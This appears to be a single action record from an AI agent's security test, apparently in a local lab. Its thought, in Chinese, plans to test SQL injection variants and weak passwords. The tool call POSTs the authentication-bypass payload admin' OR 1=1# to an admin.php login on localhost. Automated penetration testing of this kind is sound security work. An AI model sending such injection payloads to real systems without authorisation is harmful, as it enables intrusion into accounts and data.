# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 批量测试多种SQL注入变体与弱口令组合

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 观察响应差异判断绕过或枚举","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"method":"POST","post-params":"username=admin' OR 1=1#\u0026password=x","redirect-times":0,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:32843/admin.php"},"human_readable_thought":"批量测试多种SQL注入变体与弱口令组合","identifier":"test_sqli_variants_and_weak_creds","next_movements":[{"id":"auth_sqli_bypass","op":"doing"},{"id":"auth_weak_creds","op":"doing"}]}
```

